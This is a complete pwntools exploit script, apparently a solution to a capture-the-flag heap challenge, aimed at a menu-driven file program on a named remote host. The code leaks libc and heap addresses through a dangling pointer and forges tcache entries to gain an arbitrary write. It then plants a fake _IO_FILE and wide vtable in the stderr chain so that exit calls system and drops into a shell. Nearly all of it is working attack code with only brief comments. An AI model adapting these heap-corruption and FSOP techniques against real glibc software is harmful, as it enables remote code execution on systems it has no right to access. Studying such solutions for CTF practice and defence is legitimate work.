#!/usr/bin/env python3
from pwn import *
import re

context.binary = exe = ELF('./prob', checksec=False)
libc = ELF('./libc.so.6', checksec=False)
context.log_level = 'info'

HOST = 'chall.blackpinker.com'
PORT = 20294
LD   = './ld-linux-x86-64.so.2'

# Offsets for the Docker libc you extracted.
# They are also looked up from symbols when possible.
OFF_UNSORTED_LEAK = 0x219d70
OFF_IO_WFILE_JUMPS = libc.symbols.get('_IO_wfile_jumps', 0x2160c0)
OFF_STDERR         = libc.symbols.get('_IO_2_1_stderr_', 0x21a6a0)
OFF_SYSTEM         = libc.symbols.get('system', 0x50d60)

class TruncatedLeak(Exception):
    pass

def start():
    if args.REMOTE:
        return remote(HOST, PORT)
    return process([LD, '--library-path', '.', './prob'])

def flat_at(size, mp):
    b = bytearray(b'\x00' * size)
    for off, val in mp.items():
        if isinstance(val, int):
            val = p64(val)
        b[off:off + len(val)] = val
    return bytes(b)

class Exploit:
    def __init__(self, io):
        self.io = io
        self.primed = False
        self.heap_page = None
        self.A = None
        self.F = None

    def sla(self, x, y):
        if isinstance(y, int):
            y = str(y).encode()
        self.io.sendlineafter(x, y)

    def menu(self, x):
        self.sla(b'$ ', x)

    def mkdir(self, slot, name):
        self.menu(3)
        self.sla(b'dir slot: ', slot)
        self.sla(b'name: ', name)

    def cd(self, slot):
        self.menu(4)
        self.sla(b'dir slot: ', slot)

    def write_file(self, idx, data, size=None):
        if size is None:
            size = len(data)
        self.menu(1)
        self.sla(b'file idx: ', idx)
        self.sla(b'size: ', size)
        self.io.send(data)

    def read_file(self, idx):
        self.menu(2)
        self.sla(b'file idx: ', idx)
        return self.io.recvuntil(b'\n1. write', drop=False)

    def ls(self):
        self.menu(5)
        return self.io.recvuntil(b'\n1. write', drop=False)

    @staticmethod
    def dir_raw(out, idx=1):
        m = re.search(rb'd  \[%d\] (.*?)\n' % idx, out, re.S)
        if not m:
            raise TruncatedLeak(f'cannot parse dir[{idx}] from output: {out[:200]!r}')
        return m.group(1)

    def leak_libc_heap_and_make_fake_dir(self):
        self.mkdir(0, b'root')
        self.cd(0)

        # 0..7: fill tcache + victim. 8: guard so victim does not merge with top.
        for i in range(9):
            self.write_file(i, bytes([0x41 + i]) * 0x78, 0x78)

        # Fill tcache[0xa0].
        for i in range(7):
            self.read_file(i)

        # Chunk 7 goes outside tcache.
        self.read_file(7)

        # calloc(0x90) reuses chunk 7. Name length 8 makes fake size == 0.
        self.mkdir(1, b'AAAABBBB')

        # Free dir1 through dangling file pointer slot 7.
        self.read_file(7)

        # Drain tcache[0xa0], so the next 0xa0 continuation chunk reuses dir1.
        for i in range(7):
            self.write_file(i, b'T' * 0x78, 0x78)

        # Allocate a large file. The continuation chunk is the freed dir1.
        self.write_file(1, b'C' * 0x1000 + b'D' * 0x88, 0x1088)

        # fs[1] still points to dir1/continuation. Its first qword is unsorted fd.
        raw = self.dir_raw(self.ls(), 1)
        if len(raw) < 6:
            raise TruncatedLeak(f'libc leak truncated: {raw.hex()}')

        libc_leak = u64(raw.ljust(8, b'\x00'))
        libc.address = libc_leak - OFF_UNSORTED_LEAK
        log.success(f'libc leak = {libc_leak:#x}')
        log.success(f'libc base = {libc.address:#x}')

        # Free big file. The continuation chunk becomes tcache entry.
        self.read_file(1)

        # fs[1] now points to a freed tcache chunk. First qword is safe-linking key.
        raw = self.dir_raw(self.ls(), 1)
        if len(raw) < 5:
            raise TruncatedLeak(f'heap leak truncated: {raw.hex()}')

        heap_key = u64(raw.ljust(8, b'\x00'))
        self.heap_page = heap_key << 12

        # Layout for the setup above.
        self.A = self.heap_page + 0x7a0
        self.F = self.A + 0x10

        log.success(f'heap_page = {self.heap_page:#x}')
        log.success(f'A / fake dir chunk = {self.A:#x}')
        log.success(f'F / fake tcache chunk = {self.F:#x}')

    def prime_initial(self):
        self.cd(0)

        # Reallocate A as continuation and forge a fake 0x90 chunk at F=A+0x10.
        # A+8 is the fake chunk size field for F, so keep it 0x91.
        payload  = p64(0x91)
        payload += p64(self.F)     # fake_dir->file[0] = F
        payload += p64(0)          # fake file size = 0
        payload += p64(0)          # fake next = 0
        payload += b'A' * (0x88 - len(payload))
        self.write_file(5, b'X' * 0x1000 + payload, 0x1088)

        # Put one real chunk into tcache[0x90], so after poisoning count stays useful.
        self.cd(0)
        self.write_file(11, b'R' * 0x68, 0x68)
        self.read_file(11)

        # Free fake chunk F via fake directory.
        self.cd(1)
        self.read_file(0)

        # Free A itself, so we can reallocate A and overwrite F->fd.
        self.cd(0)
        self.read_file(5)

    def reprime(self):
        self.cd(0)

        # Again keep one real 0x90 chunk in tcache.
        self.write_file(11, b'R' * 0x68, 0x68)
        self.read_file(11)

        # Free F and A from the previous arb_write round.
        self.read_file(9)
        self.read_file(6)

    def arb_write(self, addr, data):
        '''
        Write up to 0x68 bytes at addr.
        Constraint: addr % 16 == 8 because write_file writes data at malloc_ret + 0x18.
        '''
        assert addr % 16 == 8, hex(addr)

        if not self.primed:
            self.prime_initial()
            self.primed = True
        else:
            self.reprime()

        target = addr - 0x18
        encoded_fd = target ^ (self.F >> 12)

        # Reallocate A and poison F->fd. Keep fake size at A+8 = 0x91.
        payload  = p64(0x91)
        payload += p64(encoded_fd)
        payload += p64(0)
        payload += b'C' * (0x88 - len(payload))
        self.write_file(6, b'Y' * 0x1000 + payload, 0x1088)

        # First allocation pops F. Second allocation returns target.
        self.write_file(9, b'Z' * 0x68, 0x68)
        self.write_file(10, data.ljust(0x68, b'\x00')[:0x68], 0x68)

    def fsop_shell(self):
        IO_wfile_jumps = libc.address + OFF_IO_WFILE_JUMPS
        stderr         = libc.address + OFF_STDERR
        system_addr    = libc.address + OFF_SYSTEM

        fake    = self.heap_page + 0x3008
        wide    = fake + 0x200
        wvtable = fake + 0x300
        lock    = fake + 0x400

        log.info(f'_IO_wfile_jumps = {IO_wfile_jumps:#x}')
        log.info(f'stderr->_chain  = {stderr + 0x68:#x}')
        log.info(f'system          = {system_addr:#x}')
        log.info(f'fake FILE       = {fake:#x}')

        # Grow heap so fake/wide/wvtable/lock addresses are mapped.
        self.cd(0)
        self.write_file(12, b'M' * 0x4000, 0x4000)

        # Fake _IO_FILE. The string is the command passed to system(fp).
        # Leading spaces are fine for /bin/sh and also make flags safe enough.
        self.arb_write(fake, flat_at(0x68, {
            0x00: b'  sh;\x00\x00\x00',
            0x20: 0,     # _IO_write_base
            0x28: 1,     # _IO_write_ptr > _IO_write_base
            0x30: 0,
        }))

        self.arb_write(fake + 0x60, flat_at(0x68, {
            0x08: 0,     # _chain = NULL
            0x28: lock,  # _lock
            0x40: wide,  # _wide_data
            0x60: 0,     # _mode = 0
        }))

        self.arb_write(fake + 0xc0, flat_at(0x68, {
            0x00: 0,
            0x18: IO_wfile_jumps,  # vtable at FILE+0xd8
        }))

        # Fake wide_data.
        self.arb_write(wide, flat_at(0x68, {
            0x18: 0,
            0x20: 0,
            0x30: 0,
        }))

        self.arb_write(wide + 0x60, flat_at(0x68, {
            0x18: 0,
            0x20: 0,
        }))

        self.arb_write(wide + 0xc0, flat_at(0x68, {
            0x20: wvtable,  # wide_data->_wide_vtable at +0xe0
        }))

        # Fake wide vtable. The call path reaches wvtable+0x68.
        self.arb_write(wvtable, b'\x00' * 0x68)
        self.arb_write(wvtable + 0x60, flat_at(0x68, {
            0x08: system_addr,
        }))

        # Link fake FILE into stderr chain. This address is 8 mod 16, perfect for arb_write.
        self.arb_write(stderr + 0x68, p64(fake))

        log.success('FSOP payload installed, triggering exit...')
        self.menu(6)
        self.io.interactive()

    def run(self):
        self.leak_libc_heap_and_make_fake_dir()
        self.fsop_shell()

def main():
    # Because ls() uses %s, a rare null/newline in a leak can truncate output.
    # Restarting fixes that under ASLR.
    max_tries = 6 if not args.REMOTE else 3
    last_error = None

    for attempt in range(1, max_tries + 1):
        io = None
        try:
            log.info(f'attempt {attempt}/{max_tries}')
            io = start()
            Exploit(io).run()
            return
        except TruncatedLeak as e:
            last_error = e
            log.warning(str(e))
            if io:
                io.close()
        except (EOFError, AssertionError) as e:
            last_error = e
            log.warning(f'failed attempt: {e}')
            if io:
                io.close()

    log.failure(f'all attempts failed; last error: {last_error}')

if __name__ == '__main__':
    main()
